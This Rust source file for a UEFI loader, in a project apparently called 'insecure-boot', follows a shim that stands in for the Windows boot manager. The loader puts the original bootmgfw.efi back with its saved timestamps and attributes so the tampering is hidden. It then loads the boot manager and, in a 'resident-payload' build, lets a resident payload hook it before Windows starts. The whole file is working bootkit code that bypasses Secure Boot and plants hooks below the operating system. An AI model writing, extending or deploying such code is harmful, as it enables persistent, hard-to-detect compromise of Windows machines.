//! Restoring the Windows boot manager and handing control to it.
//!
//! The host tool replaces `bootmgfw.efi` with a shim before this loader runs,
//! and stages the original in the root of the boot volume. Putting it back —
//! with the timestamps and attributes it carried — is the first thing the
//! loader does, so that a failure anywhere later still leaves a machine that
//! boots Windows.
//!
//! The restored boot manager is then loaded from its own path. It reads its
//! device path to find the BCD store next to itself, so loading it from the
//! path rather than from the bytes it holds is what makes it work.

#[cfg(feature = "resident-payload")]
use core::ffi::c_void;
use core::mem::offset_of;
#[cfg(feature = "resident-payload")]
use core::ptr;

#[cfg(feature = "resident-payload")]
use uefi::boot::{OpenProtocolAttributes, OpenProtocolParams};
use uefi::boot::{self, LoadImageSource};
use uefi::proto::{BootPolicy, Protocol};
use uefi::{Guid, Handle, Identify, Status, guid, println};

use crate::error::{Error, Result};
use crate::fs::{self, Volume};

/// Private UEFI protocol GUID for the explicit `ib-payload` <-> `ib-loader`
/// `bootmgfw.efi` hook hand-off (`4a8b3e12-7c94-4d5f-9a21-6e0f8b4c3d72`).
///
/// Integration contract: must remain byte-for-byte identical to
/// `IB_BOOTMGFW_HOOK_GUID` in `crates/uefi-boot/src/bootmgfw/mod.rs`.
const IB_BOOTMGFW_HOOK_GUID: Guid = guid!("4a8b3e12-7c94-4d5f-9a21-6e0f8b4c3d72");

/// Private one-function UEFI protocol installed by a resident `uefi-boot`
/// (`ib-payload`) image on this loader's image handle so `bootmgfw.efi` can be
/// hooked directly between `LoadImage` and `StartImage`.
///
/// Integration contract: ABI layout and [`IB_BOOTMGFW_HOOK_GUID`] must remain
/// identical to `IbBootmgfwHookProtocol` in
/// `crates/uefi-boot/src/bootmgfw/mod.rs`.
#[repr(C)]
struct IbBootmgfwHookProtocol {
    /// Places the payload's `bootmgfw.efi` hooks on the freshly loaded image
    /// handle before `StartImage` transfers control to it.
    hook_bootmgfw: unsafe extern "efiapi" fn(Handle) -> Status,
}

// SAFETY: `IB_BOOTMGFW_HOOK_GUID` is the private integration GUID under which
// `uefi-boot` installs an `IbBootmgfwHookProtocol` table with identical
// `#[repr(C)]` layout.
unsafe impl Identify for IbBootmgfwHookProtocol {
    const GUID: Guid = IB_BOOTMGFW_HOOK_GUID;
}

impl Protocol for IbBootmgfwHookProtocol {}

const _: () = {
    assert!(size_of::<IbBootmgfwHookProtocol>() == 8);
    assert!(align_of::<IbBootmgfwHookProtocol>() == 8);
    assert!(offset_of!(IbBootmgfwHookProtocol, hook_bootmgfw) == 0);
    assert!(matches!(
        IB_BOOTMGFW_HOOK_GUID.to_bytes(),
        [
            0x12, 0x3e, 0x8b, 0x4a, 0x94, 0x7c, 0x5f, 0x4d, 0x9a, 0x21, 0x6e, 0x0f, 0x8b, 0x4c,
            0x3d, 0x72,
        ]
    ));
};

/// Where the firmware expects the Windows boot manager.
pub const PATH: &str = r"\EFI\Microsoft\Boot\bootmgfw.efi";

/// Where the host tool stages the original boot manager.
pub const BACKUP: &str = r"\ib-bootmgfw.efi";

/// Where the shim looks for `MokManager`, next to itself.
pub const MOK_MANAGER: &str = r"\EFI\Microsoft\Boot\mmx64.efi";

/// Where the shim looks for the loader it runs: this image, under the name it
/// was staged with. The file can go while the image runs, because the
/// firmware loaded it into memory already.
pub const RENAMED_LOADER: &str = r"\EFI\Microsoft\Boot\grubx64.efi";

/// Puts the original boot manager back, with the metadata it had before the
/// host tool replaced it.
///
/// # Errors
///
/// Fails if the backup cannot be read, or the shim cannot be replaced by it.
pub fn restore(volume: &mut Volume) -> Result<()> {
    let (bytes, saved) = volume.read_saved(BACKUP)?;

    volume.delete(PATH)?;
    volume.write_saved(PATH, &bytes, &saved)?;

    println!("insecure-boot: the Windows boot manager is back in place");

    Ok(())
}

/// Loads the restored boot manager from its own path and starts it.
///
/// Starting it does not return on a machine that boots: coming back means
/// Windows did not, and that is reported as the error it is.
///
/// # Errors
///
/// Fails if the image cannot be loaded from its path, or it returns instead
/// of booting Windows.
pub fn start() -> Result<()> {
    let device_path = fs::file_device_path(PATH)
        .inspect_err(|e| println!("insecure-boot: bootmgfw start failed: {e}"))?;
    println!("insecure-boot: bootmgfw device path resolved");

    let image = boot::load_image(
        boot::image_handle(),
        LoadImageSource::FromDevicePath {
            device_path: &device_path,
            boot_policy: BootPolicy::ExactMatch,
        },
    )
    .inspect_err(|e| println!("insecure-boot: bootmgfw start failed: {e}"))?;
    println!("insecure-boot: bootmgfw loaded");

    // `payload::run` retains payload `LOADER_CODE` pages only under
    // `resident-payload` (see `payload.rs`) and calls `boot::free_pages`
    // otherwise, so invoking a hook protocol without it would use freed memory.
    #[cfg(feature = "resident-payload")]
    invoke_payload_hook(image);
    #[cfg(not(feature = "resident-payload"))]
    println!("insecure-boot: non-resident: skipping payload bootmgfw hook");

    println!("insecure-boot: bootmgfw calling start_image");

    boot::start_image(image)
        .inspect_err(|e| println!("insecure-boot: bootmgfw start failed: {e}"))?;

    Err(Error::BootManagerReturned)
}

/// Invokes and withdraws the payload's [`IbBootmgfwHookProtocol`] on this
/// loader's image handle, if a resident payload installed it.
///
/// Absence of the protocol is non-fatal (for example, when running a payload
/// that does not participate in `bootmgfw.efi` hooking) and is logged before
/// continuing to `StartImage`.
#[cfg(feature = "resident-payload")]
fn invoke_payload_hook(image: Handle) {
    let owner = boot::image_handle();
    // SAFETY: `IB_BOOTMGFW_HOOK_GUID` is a private integration protocol
    // installed by a resident payload on `owner` with `IbBootmgfwHookProtocol`
    // layout; `GetProtocol` borrows it transiently without changing ownership,
    // and we drop the `ScopedProtocol` strictly before uninstalling it.
    let opened = unsafe {
        boot::open_protocol::<IbBootmgfwHookProtocol>(
            OpenProtocolParams {
                handle: owner,
                agent: owner,
                controller: None,
            },
            OpenProtocolAttributes::GetProtocol,
        )
    };

    let (hook_fn, interface) = match opened {
        Ok(proto) => {
            let Some(table) = proto.get() else {
                println!(
                    "insecure-boot: payload bootmgfw hook protocol has null interface, skipping"
                );
                return;
            };
            let hook_fn = table.hook_bootmgfw;
            let interface = ptr::from_ref(table).cast::<c_void>();
            drop(proto);
            (hook_fn, interface)
        }
        Err(error) => {
            println!(
                "insecure-boot: no payload bootmgfw hook protocol ({}), skipping",
                error.status()
            );
            return;
        }
    };

    // SAFETY: `hook_fn` was published by the resident payload via
    // `IbBootmgfwHookProtocol`, `image` is the freshly loaded, quiescent
    // `bootmgfw.efi` image handle returned by `boot::load_image`, and boot
    // services remain active on the single-core BSP.
    let status = unsafe { hook_fn(image) };
    println!("insecure-boot: payload bootmgfw hook -> {status}");

    // SAFETY: `interface` is the exact interface pointer opened on `owner`
    // under `IB_BOOTMGFW_HOOK_GUID`, its `ScopedProtocol` has been dropped,
    // and no consumer invokes it once `bootmgfw.efi` starts.
    let uninstall =
        unsafe { boot::uninstall_protocol_interface(owner, &IB_BOOTMGFW_HOOK_GUID, interface) };
    if let Err(error) = uninstall {
        println!("insecure-boot: payload bootmgfw hook uninstall failed: {error}");
    }
}
